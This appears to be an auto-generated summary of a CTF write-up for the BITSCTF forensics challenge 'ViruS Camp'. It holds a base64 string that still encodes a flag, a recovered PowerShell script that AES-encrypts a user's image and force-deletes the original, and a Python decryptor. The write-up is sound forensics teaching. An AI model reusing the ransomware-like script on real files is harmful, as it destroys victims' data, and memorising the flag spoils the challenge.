# ViruS Camp

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-21284CD102B08747`
> Repository: kossiitkgp/ctf-writeups
> Original path: BITSCTF/dfir/viruscamp/README.md
> Source: https://github.com/kossiitkgp/ctf-writeups/blob/6bf2baabd59a04a140692ba724ae05ba08198d00/BITSCTF/dfir/viruscamp/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: forensics

**Category:** `forensics`
**Subcategory:** `general`
**Platform:** BITSCTF
**Difficulty:** 

## Description

Public bitsctf write-up for ViruS Camp.

## Concept

Reproduce the documented solution for ViruS Camp and recover the flag.

## Objective

Reproduce the documented solution for ViruS Camp and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3

## Tools

file, pycryptodome

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
❯ echo "VGhlIDFzdCBmbGFnIGlzOiBCSVRTQ1RGe0gwd19jNG5fdlNfYzBkM19sM3RfeTB1X3B1Ymwxc2hfbTRsMWNpb3VzX2V4NzNuc2kwbnNfU09fZWFzaWx5Pz9fNWE3YjMzNmN9" | base64 -d
The 1st flag is: <REDACTED_FLAG>⏎
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```bash
$password = <REDACTED_SECRET>"
$salt = [Byte[]](0x01,0x02,0x03,0x04,0x05,0x06,0x07,0x08)
$iterations = 10000
$keySize = 32
$ivSize = 16

$deriveBytes = New-Object System.Security.Cryptography.Rfc2898DeriveBytes($password, $salt, $iterations)
$key = $deriveBytes.GetBytes($keySize)
$iv = $deriveBytes.GetBytes($ivSize)

$inputFile = "C:\\Users\\vboxuser\\Desktop\\flag.png"
$outputFile = "C:\\Users\\vboxuser\\Desktop\\flag.enc"

$aes = [System.Security.Cryptography.Aes]::Create()
$aes.Key = $key
$aes.IV = $iv
$aes.Mode = [System.Security.Cryptography.CipherMode]::CBC
$aes.Padding = [System.Security.Cryptography.PaddingMode]::PKCS7

$encryptor = $aes.CreateEncryptor()

$plainBytes = [System.IO.File]::ReadAllBytes($inputFile)

$outStream = New-Object System.IO.FileStream($outputFile, [System.IO.FileMode]::Create)
$cryptoStream = New-Object System.Security.Cryptography.CryptoStream($outStream, $encryptor, [System.Security.Cryptography.CryptoStreamMode]::Write)

$cryptoStream.Write($plainBytes, 0, $plainBytes.Length)
$cryptoStream.FlushFinalBlock()

$cryptoStream.Close()
$outStream.Close()

Remove-Item $inputFile -Force
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```py
from Crypto.Cipher import AES
from Crypto.Protocol.KDF import PBKDF2

password = <REDACTED_SECRET>"  
salt = bytes([0x01, 0x02, 0x03, 0x04, 0x05, 0x06, 0x07, 0x08])  
iterations = 10000
key_size = 32  
iv_size = 16  

key_iv = PBKDF2(password, salt, dkLen=key_size + iv_size, count=iterations)
key = key_iv[:key_size]
iv = key_iv[key_size:]

input_file = "flag.enc"
output_file = "flag.png"

with open(input_file, "rb") as f:
    encrypted_data = f.read()

cipher = AES.new(key, AES.MODE_CBC, iv)
decrypted_data = cipher.decrypt(encrypted_data)

pad_length = decrypted_data[-1]
decrypted_data = decrypted_data[:-pad_length]

with open(output_file, "wb") as f:
    f.write(decrypted_data)

print(f"Decryption complete! Saved as {output_file}")
```

## Source

- Repository: `kossiitkgp/ctf-writeups`
- Path: `BITSCTF/dfir/viruscamp/README.md`
- Commit: `6bf2baabd59a04a140692ba724ae05ba08198d00`
- URL: https://github.com/kossiitkgp/ctf-writeups/blob/6bf2baabd59a04a140692ba724ae05ba08198d00/BITSCTF/dfir/viruscamp/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
